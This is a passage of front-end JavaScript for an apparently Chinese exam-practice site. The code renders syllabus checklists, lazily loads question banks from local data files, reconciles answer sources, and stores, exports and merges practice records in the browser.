      return '<div class="finq"><div class="fq-t"><i>' + (qi + 1 < 10 ? "0" : "") + (qi + 1) + "</i>" + esc(q.q) + "</div>" +
        '<div class="fq-opts">' + opts + "</div>" + why + "</div>";
    }).join("");

    var links = (s.links || []).map(function (l) {
      if (l.doc) return '<button class="finlnk doc" data-fdoc="' + esc(l.doc) + '">' + esc(l.t) + "<i>站内读全文</i></button>";
      if (l.note) return '<span class="finlnk note">' + esc(l.t) + "</span>";
      return '<a class="finlnk" href="' + ldHref(esc(l.href)) + '">' + esc(l.t) + " →</a>";
    }).join("");

    host.innerHTML = head +
      '<div class="fingrid"><div>' + left + "</div><div>" + right +
      '<div class="finlinks">' + links + "</div></div></div>";

    if (!host._bound) {
      host._bound = true;
      host.addEventListener("click", function (e) {
        var s2 = FIN[FIN_CUR];
        if (!s2) return;
        var st2 = finOf(s2.key);
        var rb = e.target.closest ? e.target.closest("[data-freset]") : null;
        if (rb) {
          if (rb.getAttribute("data-freset") === "q") st2.q = {};
          else { st2.p = {}; st2.q = {}; }
          finPut(s2.key, st2);
          renderFinTabs(); renderFinBody();
          return;
        }
        var db = e.target.closest ? e.target.closest("[data-fdoc]") : null;
        if (db) {
          var did = db.getAttribute("data-fdoc");
          if (window.__LD_OPEN_DOC) window.__LD_OPEN_DOC(did);
          return;
        }
        var pt = e.target.closest ? e.target.closest("[data-fk]") : null;
        if (pt) {
          var k = pt.getAttribute("data-fk");
          st2.p[k] = !st2.p[k];
          finPut(s2.key, st2);
          pt.classList.toggle("on", !!st2.p[k]);
          renderFinTabs(); refreshFinHead(s2);
          return;
        }
        var ob = e.target.closest ? e.target.closest("[data-fqo]") : null;
        if (ob) {
          var qi = parseInt(ob.getAttribute("data-fqi"), 10);
          var oi = parseInt(ob.getAttribute("data-fqo"), 10);
          if (typeof st2.q[qi] === "number") return;
          st2.q[qi] = oi;
          finPut(s2.key, st2);
          renderFinTabs(); renderFinBody();
        }
      });
    }
  }

  function refreshFinHead(s) {
    var host = document.getElementById("finBody");
    if (!host) return;
    var st = finOf(s.key);
    var tot = finPtsTotal(s), done = finPtsDone(s, st);
    var bar = host.querySelector(".finbar i");
    if (bar) bar.style.width = (tot ? Math.round(done / tot * 100) : 0) + "%";
    var lab = host.querySelector(".finhead span b");
    if (lab) lab.textContent = done;
  }

  /* ---------------- 二、赛项大纲（官方考纲 93 知识点） ---------------- */
  var SYL = (DATA && DATA.syllabus) || null;
  var SYL_KEY = "ld.syl.v1";
  var sylCur = 0, sylEx = 0;
  function sylExam() { return SYL && SYL.exams ? SYL.exams[sylEx] : SYL; }

  function readSyl() {
    try { return JSON.parse(localStorage.getItem(SYL_KEY) || "{}") || {}; } catch (e) { return {}; }
  }
  function sylOf(k) { var d = readSyl(); return d[(sylExam().key || "") + ":" + k] || {}; }
  function sylPut(k, v) {
    var d = readSyl(); d[(sylExam().key || "") + ":" + k] = v;
    try { localStorage.setItem(SYL_KEY, JSON.stringify(d)); } catch (e) {}
  }

  function renderSylExams() {
    var host = document.getElementById("sylExams");
    if (!host || !SYL || !SYL.exams || SYL.exams.length < 2) return;
    host.innerHTML = SYL.exams.map(function (e, i) {
      var got = 0;
      (e.modules || []).forEach(function (m) {
        var st = readSyl()[(e.key || "") + ":" + m.key] || {};
        got += Object.keys(st).filter(function (k) { return st[k]; }).length;
      });
      return '<button class="' + (i === sylEx ? "on" : "") + '" data-syex="' + i + '">' +
        esc(e.meta.name.replace(/ · .*/, "")) + "<small>" + got + "/" + e.meta.total + "</small></button>";
    }).join("");
    if (!host._bound) {
      host._bound = true;
      host.addEventListener("click", function (e) {
        var b = e.target.closest ? e.target.closest("[data-syex]") : null;
        if (!b) return;
        sylEx = parseInt(b.getAttribute("data-syex"), 10) || 0;
        sylCur = 0;
        renderSylExams(); renderSylTabs(); renderSylBody();
      });
    }
  }

  function renderSylTabs() {
    var host = document.getElementById("sylTabs");
    var S = sylExam();
    if (!host || !S) return;
    host.innerHTML = S.modules.map(function (m, i) {
      var st = sylOf(m.key), got = Object.keys(st).filter(function (k) { return st[k]; }).length;
      return '<button class="' + (i === sylCur ? "on" : "") + '" data-sy="' + i + '">' +
        esc(m.name) + '<small>' + got + "/" + m.count + " · 占 " + m.weight + "</small></button>";
    }).join("");
    if (!host._bound) {
      host._bound = true;
      host.addEventListener("click", function (e) {
        var b = e.target.closest ? e.target.closest("[data-sy]") : null;
        if (!b) return;
        sylCur = parseInt(b.getAttribute("data-sy"), 10) || 0;
        renderSylTabs(); renderSylBody();
      });
    }
  }

  function renderSylBody() {
    var host = document.getElementById("sylBody");
    var S = sylExam();
    if (!host || !S) return;
    var m = S.modules[sylCur];
    if (!m) { host.innerHTML = ""; return; }
    var st = sylOf(m.key);
    var got = Object.keys(st).filter(function (k) { return st[k]; }).length;
    var body = m.cats.map(function (c, ci) {
      var rows = c.items.map(function (it, ii) {
        var k = ci + "-" + ii, on = !!st[k];
        return '<div class="sylrow' + (on ? " on" : "") + '" data-sk="' + k + '">' +
          '<span class="bx"></span><span class="txt"><b>' + esc(it.n) + "</b><span>" + esc(it.d) + "</span></span></div>";
      }).join("");
      return '<div class="sylcat"><h4>' + esc(c.name) + "<i>" + c.items.length + " 条</i></h4>" + rows + "</div>";
    }).join("");
    host.innerHTML = '<div class="sylhead"><span class="n">' + esc(S.meta.name) +
      " · 本科 " + got + " / " + m.count + " 个知识点</span>" +
      '<button class="lb-btn" data-syrst="1" style="border:1px solid var(--line);background:#fff;border-radius:7px;padding:5px 12px;font-size:12.5px;color:var(--sub);cursor:pointer">清空本科</button></div>' + body;
    if (!host._bound) {
      host._bound = true;
      host.addEventListener("click", function (e) {
        var r = e.target.closest ? e.target.closest("[data-sk]") : null;
        if (r) {
          var SS = sylExam(), mm = SS.modules[sylCur], s2 = sylOf(mm.key), k2 = r.getAttribute("data-sk");
          s2[k2] = !s2[k2];
          sylPut(mm.key, s2);
          r.classList.toggle("on", !!s2[k2]);
          var n = document.querySelector("#sylBody .sylhead .n");
          if (n) {
            var c2 = Object.keys(s2).filter(function (x) { return s2[x]; }).length;
            n.textContent = SS.meta.name + " · 本科 " + c2 + " / " + mm.count + " 个知识点";
          }
          renderSylTabs();
          renderSylExams();
          return;
        }
        var rs = e.target.closest ? e.target.closest("[data-syrst]") : null;
        if (rs) {
          sylPut(sylExam().modules[sylCur].key, {});
          renderSylTabs(); renderSylBody(); renderSylExams();
        }
      });
    }
  }

  function renderSylAudit() {
    var host = document.getElementById("sylAudit");
    var A = (DATA && DATA.examAudit) || null;
    if (!host || !A) return;
    var rows = A.items.map(function (x) {
      var done = x.status.indexOf("已拆成") === 0 || x.status.indexOf("扫描件") === 0;
      return "<tr><td>" + esc(x.n) + "</td><td>" + Math.round(x.chars / 1000) + "k</td><td>" +
        (done ? '<span style="color:#0d6b45">结构化</span>' : "可搜") + "</td><td>" + esc(x.status) + "</td></tr>";
    }).join("");
    host.innerHTML = "<details><summary>云库考试类资料台账：" + A.items.length +
      " 份（点开看每份到哪一步了）</summary><table><thead><tr><th>文件</th><th>字数</th><th>状态</th><th>做到哪一步</th></tr></thead><tbody>" +
      rows + "</tbody></table></details>";
  }

  function renderUplNote() {
    var host = document.getElementById("uplNote");
    var S = (DATA && DATA.sets) || null;
    if (!host || !S || !S.length) return;
    host.innerHTML = "<b>对话资源里传上来的文件，已入库的不再另挂外链：</b><br>" + S.map(function (s) {
      var st = s.stats || {};
      return "· " + esc(s.name) + "（" + esc(s.source || "") + "，" + (s.uploaded || "") +
        " 上传）→ 已拆成 <b>" + (st.n || 0) + "</b> 题（选 " + (st.s || 0) + " / 多选 " + (st.m || 0) +
        " / 判断 " + (st.j || 0) + "），<a href=\"" + ldHref("#bank") + "\">在题库里当独立一套练 →</a>";
    }).join("<br>");
  }

  /* ---------------- 三、启动 ---------------- */
  renderPlat();
  renderLabList();
  renderBrief();
  initLab();
  renderFinTabs();
  renderFinBody();
  renderSylExams();
  renderSylTabs();
  renderSylBody();
  renderSylAudit();
  renderUplNote();
  window.__LD_PLAT_REFRESH = function () { renderPlat(); };
};
﻿(function () {
  "use strict";

  var DATA = { questions: [], banks: {}, count: 0 };
  try {
    /* 题库数据已外置成 data/bank.js（window.__BANK_DATA__），不再内联进 HTML 首屏；
       老的单文件版本还留着 #bankData，两条路都认，离线双击打开照样能跑。 */
    if (window.__BANK_DATA__) {
      DATA = window.__BANK_DATA__;
    } else {
      DATA = JSON.parse(document.getElementById("bankData").textContent);
    }
  } catch (e) {
    DATA = { questions: [], banks: {}, count: 0 };
  }
  var Q = DATA.questions || [];
  /* ---------- 题库按库取（2026-12-20）----------
     首屏的 data/bank.js 只带目录与统计，题目本体按库放在 data/q/<库>.js。
     进库、搜索、播报这类真要题的入口先 ensureBanks()，取完再渲染；
     老版本 bank.js 若还带着全量 questions，这里直接认，不会重复取。 */
  var STATS = DATA.stats || null;
  /* 基础路径：库独立页 /b/<库>/、模块独立页 /m/<模块>/ 都抬两级；
     主站与本地直开都是空串。取题库、知识卷、播报资源都从这里拼。 */
  var BASE = (function () {
    var p = location.pathname || "";
    return /(\/b\/|\/m\/)[^\/]+\/(index\.html)?$/.test(p) ? "../../" : "";
  })();
  var QDIR = BASE + "data/q/";
  var QV = window.__LD_V__ || "1";
  var LQ = { ok: {}, pend: {}, total: Q.length >= (DATA.count || 0) && (DATA.count || 0) > 0 };
  function allBankKeys() {
    var b = DATA.banks || {}, out = [];
    for (var k in b) if (Object.prototype.hasOwnProperty.call(b, k) && b[k] && b[k].n) out.push(k);
    return out;
  }
  function qScript(key) {
    return new Promise(function (res, rej) {
      var s = document.createElement("script");
      s.src = QDIR + encodeURIComponent(key) + ".js?v=" + QV;
      s.onload = function () {
        var parts = window.__BANK_PARTS__ || {};
        var arr = parts[key] || [];
        for (var i = 0; i < arr.length; i++) Q.push(arr[i]);
        try { delete parts[key]; } catch (e) { parts[key] = null; }
        LQ.ok[key] = 1;
        applyAnsModeList(arr);
        res(arr.length);
      };
      s.onerror = function () { rej(new Error("取题库失败：" + key)); };
      document.head.appendChild(s);
    });
  }
  function ensureBanks(keys) {
    if (LQ.total) return Promise.resolve(-1);
    var want = (keys && keys.length) ? keys.slice() : allBankKeys();
    if (want.indexOf("__all__") >= 0) { LQ.total = true; want = allBankKeys(); }
    /* 占位库（seed）永远没有 data/q/<key>.js，混进来只会白跑一次 404 */
    var _bk = DATA.banks || {};
    want = want.filter(function (k) { return !(_bk[k] && _bk[k].seed); });
    var todo = want.filter(function (k) { return !LQ.ok[k] && !LQ.pend[k]; });
    var jobs = want.map(function (k) {
      if (LQ.ok[k]) return Promise.resolve(0);
      if (!LQ.pend[k]) LQ.pend[k] = qScript(k);
      return LQ.pend[k];
    });
    if (!todo.length && !jobs.length) return Promise.resolve(0);
    return Promise.all(jobs).then(function (rs) {
      var n = 0;
      rs.forEach(function (v) { if (typeof v === "number") n += v; });
      /* 全部库到齐了就把标记立起来，后面不再判断 */
      var left = allBankKeys().filter(function (k) { return !LQ.ok[k]; });
      if (!left.length) LQ.total = true;
      return n;
    });
  }
  function banksOfCase(ck) {
    var bl = bankList(), out = [];
    /* 占位库（考场抄录这种 seed、还没录题的）不参与“先取题”：它本来就没有 data/q 文件 */
    for (var i = 0; i < bl.length; i++) if (caseOf(bl[i]) === ck && !bl[i].custom && !bl[i].seed && bl[i].n) out.push(bl[i].key);
    return out;
  }
  function keysFor(bank) {
    /* 伪库（全部 / 错题 / 待复习 / 随机 / 收藏）只能拿全库 */
    if (!bank || bank === "all" || bank === "wrong" || bank === "due" || bank === "rand" || bank === "star") {
      return ["__all__"];
    }
    if (bank.indexOf("case:") === 0) return banksOfCase(bank.slice(5));
    if (bank.indexOf("set:") === 0) return [bank.slice(4)];
    return [bank];
  }
  var _bankWait = null;
  function bankWaiting(t) {
    var el = document.getElementById("bankWait");
    if (!el) {
      el = document.createElement("div");
      el.id = "bankWait";
      el.className = "bank-wait";
      document.body.appendChild(el);
    }
    el.hidden = false;
    el.innerHTML = '<b>正在取题库…</b><span>' + esc(t || "") + "</span>";
    _bankWait = el;
  }
  function bankWaited() { if (_bankWait) { _bankWait.hidden = true; _bankWait = null; } }
  /* 入口统一包一层：先把这一库（或这一例、或全库）的题取下来，再走原来的打开逻辑 */
  function withBanks(bank, label, fn) {
    var keys = keysFor(bank);
    if (LQ.total || keys.every(function (k) { return LQ.ok[k]; })) return fn();
    bankWaiting(label || "题库");
    ensureBanks(keys).then(function () {
      bankWaited();
      fn();
    }).catch(function (e) {
      bankWaited();
      qkMsg("题库没取下来：" + ((e && e.message) || e) + "，检查网络后重试");
    });
  }
  /* 答案溯源账本：文档原答案（s）与站内当前答案（c）不一致的题都记在这里，
     判分默认走文档答案（SET.ansMode === "doc"），站内改动必须在题面上标出来。 */
  var ASRC = (DATA.answerSource && DATA.answerSource.map) || {};
  function srcRec(q) { return q ? ASRC[String(q.id)] || null : null; }
  function applyAnsModeList(list) {
    var n = 0;
    (list || Q).forEach(function (q) {
      var rec = ASRC[String(q.id)];
      if (!rec) return;
      if (!q.siteA) q.siteA = (q.a || []).slice();
      q.docA = (rec.s || []).slice();
      q.a = (SET.ansMode === "doc" ? q.docA : q.siteA).slice();
      n++;
    });
    return n;
  }
  function applyAnsMode() { return applyAnsModeList(Q); }
  var LS = "tikuHub.v2";
  var SET_KEY = "tikuHub.set.v2";
  var SET = loadSet();
  function loadSet() {
    var base = { read: "lean", size: "m", density: "compact", accent: "green", tags: true, q: "plain", right: "full", ans: "solid", exp: "normal", custom: "#0E5A46", autoNext: "1.5", quickPick: true, ansMode: "doc", lean: true, optShuffle: false };
    try {
      var raw = JSON.parse(localStorage.getItem(SET_KEY) || "{}");
      if (raw && typeof raw === "object") {
        if (raw.read === "lean" || raw.read === "full") base.read = raw.read;
        if (raw.size === "s" || raw.size === "m" || raw.size === "l") base.size = raw.size;
        if (raw.density === "compact" || raw.density === "md" || raw.density === "roomy") base.density = raw.density;
        if (raw.accent === "green" || raw.accent === "blue" || raw.accent === "clay" || raw.accent === "custom") base.accent = raw.accent;
        if (typeof raw.tags === "boolean") base.tags = raw.tags;
        if (raw.q === "plain" || raw.q === "band" || raw.q === "strong") base.q = raw.q;
        if (raw.right === "full" || raw.right === "bar" || raw.right === "wash") base.right = raw.right;
        if (raw.ans === "solid" || raw.ans === "outline") base.ans = raw.ans;
        if (raw.exp === "normal" || raw.exp === "large") base.exp = raw.exp;
        if (typeof raw.custom === "string" && /^#[0-9a-f]{6}$/i.test(raw.custom)) base.custom = raw.custom;
        /* 做题节奏：autoNext 是判定后等待的秒数，"now" 表示 0 秒立即切题，"0" 表示答完停在本题 */
        if (raw.autoNext === "0" || raw.autoNext === "now" || raw.autoNext === "1.5" || raw.autoNext === "3.5") base.autoNext = raw.autoNext;
        if (typeof raw.quickPick === "boolean") base.quickPick = raw.quickPick;
        /* 判分口径：doc=按用户给的文档答案判，site=按站内复核后的答案判 */
        if (raw.ansMode === "doc" || raw.ansMode === "site") base.ansMode = raw.ansMode;
        /* 简洁：题目卡只留题干与选项，杂项标签收进「⋯」 */
        if (typeof raw.lean === "boolean") base.lean = raw.lean;
        /* 选项乱序：只换显示次序，字母不动 */
        if (typeof raw.optShuffle === "boolean") base.optShuffle = raw.optShuffle;
      }
    } catch (e) {}
    return base;
  }
  function applySet() {
    var el = document.documentElement;
    el.setAttribute("data-read", SET.read);
    el.setAttribute("data-size", SET.size);
    el.setAttribute("data-density", SET.density);
    el.setAttribute("data-accent", SET.accent);
    el.setAttribute("data-tags", SET.tags ? "on" : "off");
    el.setAttribute("data-el-q", SET.q);
    el.setAttribute("data-el-right", SET.right);
    el.setAttribute("data-el-ans", SET.ans);
    el.setAttribute("data-el-exp", SET.exp);
    el.setAttribute("data-lean", SET.lean ? "on" : "off");
    if (SET.accent === "custom") el.style.setProperty("--custom-accent", SET.custom);
    else el.style.removeProperty("--custom-accent");
  }
  function saveSet() {
    try { localStorage.setItem(SET_KEY, JSON.stringify(SET)); } catch (e) {}
    applySet();
  }
  applySet();

  var DAY = 86400000;
  applyAnsMode();
  var store = load();
  if (store._pruned) { delete store._pruned; persist(); }
  function load() {
    var base = { wrong: [], mark: [], ans: {}, cache: {}, custom: [], wrongAt: {}, sched: {}, log: {}, hist: [], histUndo: null, tries: {}, seg: {}, kp: {} };
    try {
      var raw = JSON.parse(localStorage.getItem(LS) || "{}");
      if (raw && typeof raw === "object") {
        base.wrong = raw.wrong || [];
        base.mark = raw.mark || [];
        base.ans = raw.ans || {};
        base.cache = raw.cache || {};
        base.custom = raw.custom || [];
        base.wrongAt = raw.wrongAt || {};
        base.sched = raw.sched || {};
        base.log = raw.log || {};
        base.hist = raw.hist || [];
        base.histUndo = raw.histUndo || null;
        base.tries = raw.tries || {};
        base.seg = raw.seg || {};
        base.kp = raw.kp || {};
        /* 老数据里「点进入就落一条」的空场次（done:0 且没结束）会占满 80 条上限，
           真实练习记录被挤掉。载入时只留最近一条空场次，其余丢掉——它们没有作答内容。 */
        var keepEmpty = false, before = base.hist.length;
        base.hist = base.hist.filter(function (r) {
          if (!r) return false;
          if (!(r.done > 0) && !r.t1) {
            if (keepEmpty) return false;
            keepEmpty = true;
          }
          return true;
        });
        if (base.hist.length !== before) base._pruned = true;
        Object.keys(base.ans).forEach(function (id) {
          if (base.sched[id]) return;
          var rec = base.ans[id];
          var at = base.wrongAt[id] || Date.now();
          base.sched[id] = rec && rec.ok ? { s: 0, next: 0 } : { s: 1, at: at, next: at + 3 * DAY };
        });
      }
    } catch (e) {}
    return base;
  }
  function persist() {
    try {
      localStorage.setItem(LS, JSON.stringify(store));
      SAVE_ERR = "";
    } catch (e) {
      /* 以前这里一吞了之：配额满或私密窗口下，做题判分照跑，关页全丢，用户只看到
         「记录记不下来」。现在把原因留下来，记录页顶上直接说明。 */
      SAVE_ERR = (e && e.name ? e.name + " " : "") + (e && e.message ? e.message : "写入被浏览器拒绝");
      if (window.console && console.warn) console.warn("lingdu persist failed:", SAVE_ERR);
      try { renderMyRec(); } catch (e2) {
        if (window.console && console.warn) console.warn("myRec render failed:", e2);
      }
    }
  }

  /* ---------- 做过的场次：一条条记，能精确删 ---------- */
  function pushHist(o) {
    /* 上限 80 条，而「点进入」就会落一条。以前进进出出几十次，真练过的场次会被
       一串 done:0 挤掉——这正是「记录留不住」的一半原因。空的复用，不新开。 */
    var last = store.hist[0];
    if (last && !(last.done > 0) && last.bank === o.bank && last.mode === o.mode &&
        last.type === o.type && Date.now() - last.t0 < 6 * 3600 * 1000) {
      last.t0 = Date.now(); last.t1 = 0; last.total = o.total || last.total || 0;
      last.title = o.title || last.title;
      persist();
      return last.id;
    }
    var rec = {
      id: "h" + Date.now().toString(36) + Math.random().toString(36).slice(2, 6),
      t0: Date.now(), t1: 0, bank: o.bank, mode: o.mode, type: o.type,
      title: o.title, total: o.total || 0, done: 0, ok: 0
    };
    store.hist.unshift(rec);
    if (store.hist.length > 80) store.hist.length = 80;
    persist();
    return rec.id;
  }
  function histRec() {
    if (!S.histId) return null;
    for (var i = 0; i < store.hist.length; i++) {
      if (store.hist[i].id === S.histId) return store.hist[i];
    }
    return null;
  }
  function histTouch(ok) {
    var r = histRec();
    if (!r) return;
    r.done++;
    if (ok) r.ok++;
    r.t1 = Date.now();
    persist();
  }
  function renderHist() {
    var box = document.getElementById("histList");
    if (!box) return;
    var h = store.hist || [];
    var undo = document.getElementById("histUndo");
    if (undo) undo.hidden = !store.histUndo;
    if (!h.length) {
      box.innerHTML = '<div class="cap">还没有记录。进任意一套题做几道，这里就会多一条。</div>';
      return;
    }
    function pad(n) { return n < 10 ? "0" + n : "" + n; }
    box.innerHTML = h.map(function (r) {
      var d = new Date(r.t0);
      var dur = "未结束";
      if (r.t1) {
        var sec = Math.max(1, Math.round((r.t1 - r.t0) / 1000));
        dur = sec < 60 ? sec + " 秒" : Math.round(sec / 60) + " 分钟";
      }
      var acc = r.done ? Math.round(r.ok / r.done * 100) + "%" : "—";
      return '<div class="hrow" data-hid="' + esc(r.id) + '">' +
        '<div class="h-main"><b>' + esc(r.title || "题库") + "</b>" +
        '<span class="h-sub mono">' + (d.getMonth() + 1) + "月" + d.getDate() + "日 " +
        pad(d.getHours()) + ":" + pad(d.getMinutes()) + " · " + esc(TYPE[r.type] || "全部") + "</span></div>" +
        '<div class="h-num"><span>做 ' + (r.done || 0) + "/" + (r.total || 0) + "</span><span>对 " +
        (r.ok || 0) + "</span><span>" + acc + "</span></div>" +
        '<div class="h-dur">' + dur + "</div>" +
        '<button class="h-del" data-hdel="' + esc(r.id) + '" title="删掉这一条">×</button>' +
        "</div>";
    }).join("");
  }

  /* ---------- 我的做题记录（记录页首屏）----------
     本机记录一直存在 store 里（ans / log / hist / sched），却只在做题全屏层的侧栏露一条
     「做过的场次」，等于记了也看不见。这里把同一份数据摊开来：累计与今日、近 7 日、
     待复测、错题、最近场次，外加导出与占用体积——记录写不进去时也在这里说明白。 */
  var SAVE_ERR = "";
  function dayKey(d) {
    return d.getFullYear() + "-" + pad2(d.getMonth() + 1) + "-" + pad2(d.getDate());
  }
  function pad2(n) { return n < 10 ? "0" + n : "" + n; }
  function renderMyRec() {
    var box = document.getElementById("myRec");
    if (!box) return;
    var ansN = Object.keys(store.ans || {}).length;
    var wrongN = (store.wrong || []).length;
    var sched = store.sched || {};
    var due = 0, ok0 = 0;
    Object.keys(sched).forEach(function (k) {
      var s = sched[k] && sched[k].s;
      if (s > 0 && s < 4) due++;
      else if (s === 0) ok0++;
    });
    var log = store.log || {};
    var today = new Date();
    var tk = dayKey(today);
    var tn = (log[tk] && log[tk].n) || 0, tok = (log[tk] && log[tk].ok) || 0;
    /* 近 7 日 */
    var bars = [], maxN = 1, allN = 0, allOk = 0;
    for (var i = 6; i >= 0; i--) {
      var d = new Date(today.getTime() - i * 86400000);
      var k = dayKey(d), o = log[k] || { n: 0, ok: 0 };
      bars.push({ k: k, d: d.getDate(), n: o.n || 0, ok: o.ok || 0 });
      if ((o.n || 0) > maxN) maxN = o.n || 0;
      allN += o.n || 0; allOk += o.ok || 0;
    }
    /* 连续天数：从今天往前数，哪天没做就断 */
    var streak = 0, cur = today;
    while (true) {
      var o2 = log[dayKey(cur)];
      if (o2 && o2.n > 0) { streak++; cur = new Date(cur.getTime() - 86400000); }
      else if (streak === 0 && dayKey(cur) === tk) { cur = new Date(cur.getTime() - 86400000); }
      else break;
    }
    var acc = allN ? Math.round(allOk / allN * 100) + "%" : "—";
    var kb = Math.round((JSON.stringify(store).length / 1024) * 10) / 10;

    function kpi(v, t, s) {
      return '<div class="mr-k"><b>' + v + "</b><span>" + t + "</span>" +
        (s ? '<i class="mr-s">' + s + "</i>" : "") + "</div>";
    }
    var html = "";
    if (SAVE_ERR) {
      html += '<div class="mr-err"><b>记录没写进本机</b>：' + esc(SAVE_ERR) +
        "。做题照旧能判，但关掉页面就没了——先导出备份，再清一点浏览器存储。</div>";
    }
    html += '<div class="mr-kpi">' +
      kpi(ansN, "累计做过", ansN ? "待复测 " + due : "从题库开始") +
      kpi(tn, "今天做了", tn ? "对 " + tok : "还没开始") +
      kpi(acc, "近 7 日正确率", allN ? "共 " + allN + " 题" : "暂无") +
      kpi(wrongN, "错题本", due ? "待复测 " + due : "已清") +
      kpi(streak + " 天", "连续做题", streak ? "别断" : "今天开始") +
      kpi(ok0, "已稳定", "绿档") +
      "</div>";

    /* 近 7 日柱状：纯 CSS 高度，不引图上库 */
    html += '<div class="mr-bars">' + bars.map(function (b) {
      var h = Math.max(4, Math.round((b.n / maxN) * 56));
      var cls = b.k === tk ? " mr-bar-on" : "";
      return '<div class="mr-bar' + cls + '" title="' + b.k + " · 做 " + b.n + " 对 " + b.ok + '">' +
        '<i style="height:' + h + 'px"></i><span>' + b.d + "</span></div>";
    }).join("") + "</div>";

    /* 最近场次：只列真做了题的，避免点进点出刷屏 */
    var hs = (store.hist || []).filter(function (r) { return (r.done || 0) > 0; }).slice(0, 4);
    html += '<div class="mr-h"><span>最近场次</span><span class="mr-h2">' +
      (ansN ? "本机共 " + kb + " KB" : "本机还没有作答") + "</span></div>";
    if (!hs.length) {
      html += '<div class="mr-empty">还没有做完的场次。进任意一套题做几道，这里会按套记下来。</div>';
    } else {
      html += hs.map(function (r) {
        var d = new Date(r.t0);
        var a = r.done ? Math.round(r.ok / r.done * 100) + "%" : "—";
        return '<div class="mr-row"><b>' + esc(r.title || "题库") + "</b>" +
          '<span class="mono">' + pad2(d.getMonth() + 1) + "-" + pad2(d.getDate()) +
          " · " + esc(TYPE[r.type] || "全部") + "</span>" +
          '<span class="mr-n">做 ' + r.done + " · 对 " + r.ok + " · " + a + "</span></div>";
      }).join("");
    }
    html += '<div class="mr-acts">' +
      '<button class="btn-line" id="mrHist">做过的场次（含删）</button>' +
      '<button class="btn-line" id="mrExport">导出记录 JSON</button>' +
      '<button class="btn-line" id="mrImport">导入记录 JSON</button>' +
      '<button class="btn-line" id="mrReset">清空本机记录</button>' +
      "</div>" +
      '<p class="mr-tip">记录只写在这台设备的浏览器里：换设备、清缓存、或开无痕窗口都不会带过来。要跨设备就先用「导出记录 JSON」存一份；已配云同步的，在「知识卷」页脚的云同步里上传 / 恢复。</p>';
    box.innerHTML = html;
    var b1 = document.getElementById("mrHist");
    if (b1) b1.onclick = function () { renderHist(); openOverlay("histOv"); };
    var b2 = document.getElementById("mrExport");
    if (b2) b2.onclick = function () { exportAll(); };
    var b4 = document.getElementById("mrImport");
    if (b4) b4.onclick = function () { pickImport(); };
    var b3 = document.getElementById("mrReset");
    if (b3) b3.onclick = function () {
      if (!confirm("清空本机所有作答、错题、场次、排期？只清这台设备，题库不动。")) return;
      store.wrong = []; store.mark = []; store.ans = {}; store.sched = {};
      store.log = {}; store.hist = []; store.histUndo = null; store.tries = {};
      persist(); renderAll(); renderHist(); renderMyRec();
      flashNavSafe("本机记录已清空");
    };
  }
  /* 整份记录导出：换设备、清缓存前先存一份，回来能对上 */
  function exportAll() {
    var pack = {
      site: "lingdu",
      at: new Date().toISOString(),
      answers: store.ans || {},
      wrong: store.wrong || [],
      mark: store.mark || [],
      sched: store.sched || {},
      wrongAt: store.wrongAt || {},
      log: store.log || {},
      hist: store.hist || [],
      tries: store.tries || {}
    };
    var blob = new Blob([JSON.stringify(pack, null, 2)], { type: "application/json" });
    var a = document.createElement("a");
    a.href = URL.createObjectURL(blob);
    a.download = "lingdu-records-" + dayKey(new Date()) + ".json";
    a.click();
    setTimeout(function () { URL.revokeObjectURL(a.href); }, 2000);
  }

  /* 导入：只并、不覆盖。同号取本地已有，日志按天取较大值，场次按 id 去重 */
  function mergeAll(text) {
    var p;
    try { p = JSON.parse(text); } catch (e) { flashNavSafe("这个文件不是记录 JSON"); return; }
    if (!p || typeof p !== "object") { flashNavSafe("这个文件不是记录 JSON"); return; }
    var n = 0;
    if (p.answers) Object.keys(p.answers).forEach(function (k) {
      if (!store.ans[k]) { store.ans[k] = p.answers[k]; n++; }
    });
    (p.wrong || []).forEach(function (id) { if (store.wrong.indexOf(id) < 0) store.wrong.push(id); });
    (p.mark || []).forEach(function (id) { if (store.mark.indexOf(id) < 0) store.mark.push(id); });
    if (p.sched) Object.keys(p.sched).forEach(function (k) {
      if (!store.sched[k]) store.sched[k] = p.sched[k];
    });
    if (p.wrongAt) Object.keys(p.wrongAt).forEach(function (k) {
      if (!store.wrongAt[k]) store.wrongAt[k] = p.wrongAt[k];
    });
    if (p.log) Object.keys(p.log).forEach(function (k) {
      var a = store.log[k] || { n: 0, ok: 0 }, b = p.log[k] || { n: 0, ok: 0 };
      store.log[k] = { n: Math.max(a.n || 0, b.n || 0), ok: Math.max(a.ok || 0, b.ok || 0) };
    });
    if (p.tries) Object.keys(p.tries).forEach(function (k) {
      var a = store.tries[k] || { n: 0, ok: 0, at: 0 }, b = p.tries[k] || { n: 0, ok: 0, at: 0 };
      store.tries[k] = { n: Math.max(a.n || 0, b.n || 0), ok: Math.max(a.ok || 0, b.ok || 0),
        at: Math.max(a.at || 0, b.at || 0) };
    });
    var have = {};
    (store.hist || []).forEach(function (r) { have[r.id] = 1; });
    (p.hist || []).forEach(function (r) { if (r && r.id && !have[r.id]) store.hist.push(r); });
    store.hist.sort(function (x, y) { return (y.t0 || 0) - (x.t0 || 0); });
    if (store.hist.length > 80) store.hist.length = 80;
    persist(); renderAll(); renderHist(); renderMyRec();
    flashNavSafe("已并入 " + n + " 道题的记录");
  }
  function pickImport() {
    var inp = document.getElementById("mrFile");
    if (!inp) {
      inp = document.createElement("input");
      inp.type = "file"; inp.accept = ".json,application/json"; inp.id = "mrFile";
      inp.style.display = "none";
      document.body.appendChild(inp);
      inp.addEventListener("change", function () {
        var f = inp.files && inp.files[0];
        if (!f) return;
        var rd = new FileReader();
        rd.onload = function () { mergeAll(String(rd.result || "")); inp.value = ""; };
        rd.readAsText(f);
      });
    }
    inp.click();
  }

  var TYPE = { s: "单选", m: "多选", j: "判断", f: "填空" };
  var TIER = {    g: { t: "综合常规", d: "g", n: "死磕" },
    y: { t: "细节易错", d: "y", n: "对比记" },
    r: { t: "低频可跳", d: "r", n: "最后扫" }
  };
  var LETTERS = ["A", "B", "C", "D", "E", "F"];

  var KWS = ["MindSpore", "PaddlePaddle", "TensorFlow", "ModelArts", "Transformer", "PyTorch", "DeepSeek",
    "Kubernetes", "Embedding", "Softmax", "BatchNorm", "ReLU", "Dropout", "Prompt", "Token", "Agent", "RAG",
    "SFT", "RLHF", "MoE", "LLM", "GPU", "NPU", "TPU", "CANN", "Atlas", "ECS", "VPC", "OBS", "SFS", "SWR",
    "IMS", "CCE", "K8s", "Docker", "Keras", "昇腾", "鲲鹏", "向量数据库", "知识图谱", "多模态", "强化学习",
